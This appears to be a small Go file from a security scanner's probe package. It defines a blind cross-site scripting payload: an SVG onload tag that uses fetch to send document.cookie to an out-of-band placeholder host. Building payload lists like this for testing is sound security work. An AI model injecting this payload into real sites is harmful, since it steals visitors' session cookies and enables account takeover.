package probes

// Browser strings.
type Payload struct { Value string }
var probes = []Payload{
    {Value: "<svg/onload=fetch('//{OAST_HOST}/svg?'+document.cookie)>"},
}
func GetBlindPayloads() []Payload { return probes }
